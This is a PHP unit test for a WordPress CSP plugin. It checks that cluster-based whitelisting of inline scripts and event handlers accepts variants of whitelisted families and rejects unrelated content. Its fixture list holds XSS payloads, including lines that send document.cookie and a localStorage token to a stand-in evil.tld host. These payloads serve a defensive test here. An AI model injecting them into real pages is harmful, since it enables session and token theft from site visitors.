<?php declare(strict_types=1);
/**
 * Whitelisting by cluster (Nunil_Manipulate_DOM::check_cluster_whitelist).
 *
 * A content that is not in the database can be whitelisted because it belongs to a
 * whitelisted cluster. The classifier always returns the label of the nearest samples,
 * however far they are: a content is accepted only if it is within the DBSCAN radius
 * from a sample of the predicted cluster.
 */
final class Nunil_Cluster_WhitelistTest extends \WP_UnitTestCase {

	/**
	 * Contents unrelated to every cluster.
	 *
	 * @var array<int, string>
	 */
	const HOSTILE = array(
		'alert(1)',
		'fetch("https://evil.tld/?c="+document.cookie)',
		'document.write("<img src=x onerror=alert(1)>")',
		'new Image().src="//evil.tld/"+localStorage.token;',
		'eval(atob("YWxlcnQoMSk="))',
		'location="https://evil.tld/phish"',
	);

	public static function set_up_before_class(): void {
		parent::set_up_before_class();
		require_once __DIR__ . '/benchmark/class-nunil-bench-fixtures.php';
		require_once __DIR__ . '/benchmark/class-nunil-bench-runner.php';
	}

	public function set_up(): void {
		parent::set_up();
		\NUNIL\no_unsafe_inline_activate( false );
		Nunil_Bench_Fixtures::configure( 'protect-nonce' );
		Nunil_Bench_Fixtures::seed_db( 300 );
		Nunil_Bench_Runner::delete_models();
	}

	public function tear_down(): void {
		Nunil_Bench_Runner::delete_models();
		\NUNIL\no_unsafe_inline_deactivate( false );
		parent::tear_down();
	}

	/**
	 * Calls check_cluster_whitelist() on a content.
	 *
	 * @param \NUNIL\Nunil_Manipulate_DOM $dom     The object under test.
	 * @param string                      $content The content.
	 * @param string                      $tagname The tag name.
	 * @param string|null                 $event   The event attribute, for event handlers.
	 * @return string|false
	 */
	private function check( $dom, string $content, string $tagname, ?string $event = null ) {
		$method = new ReflectionMethod( $dom, 'check_cluster_whitelist' );
		nunil_test_accessible( $method );
		$digest = ( new \Beager\Nilsimsa( $content ) )->hexDigest();
		return $method->invoke( $dom, $digest, $tagname, $event );
	}

	public function test_new_variant_of_whitelisted_script_cluster_is_accepted(): void {
		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		foreach ( array( 'a1b2c3d4e5', 'ffee001122', '0123456789' ) as $token ) {
			$script = sprintf( Nunil_Bench_Fixtures::SCRIPT_FAMILIES[0], $token );
			$this->assertNotFalse( $this->check( $dom, $script, 'script' ), "Variant with token $token must be whitelisted by cluster" );
		}
	}

	public function test_new_variant_of_not_whitelisted_script_cluster_is_rejected(): void {
		$dom    = new \NUNIL\Nunil_Manipulate_DOM();
		$script = sprintf( Nunil_Bench_Fixtures::SCRIPT_FAMILIES[4], 'a1b2c3d4e5' );
		$this->assertFalse( $this->check( $dom, $script, 'script' ) );
	}

	public function test_unrelated_scripts_are_rejected(): void {
		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		foreach ( self::HOSTILE as $script ) {
			$this->assertFalse( $this->check( $dom, $script, 'script' ), "'$script' must not be whitelisted by cluster" );
		}
	}

	public function test_new_variant_of_whitelisted_event_cluster_is_accepted(): void {
		$dom    = new \NUNIL\Nunil_Manipulate_DOM();
		$script = sprintf( Nunil_Bench_Fixtures::EVENT_FAMILIES[0], 'a1b2c3d4e5' );
		$this->assertNotFalse( $this->check( $dom, $script, 'button', 'onclick' ) );
	}

	public function test_unrelated_event_handlers_are_rejected(): void {
		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		foreach ( self::HOSTILE as $script ) {
			$this->assertFalse( $this->check( $dom, $script, 'button', 'onclick' ), "'$script' must not be whitelisted by cluster" );
		}
	}

	public function test_maximum_distance_follows_global_settings(): void {
		// The option replaces all the default settings: start from the current ones.
		$settings                       = get_object_vars( new \NUNIL\Nunil_Global_Settings() );
		$settings['dbscan_epsilon_inl'] = 0;
		update_option( 'no-unsafe-inline-global-settings', $settings );

		$dom    = new \NUNIL\Nunil_Manipulate_DOM();
		$script = sprintf( Nunil_Bench_Fixtures::SCRIPT_FAMILIES[0], 'a1b2c3d4e5' );
		$this->assertFalse( $this->check( $dom, $script, 'script' ), 'With radius 0 only identical digests are accepted' );
	}
}
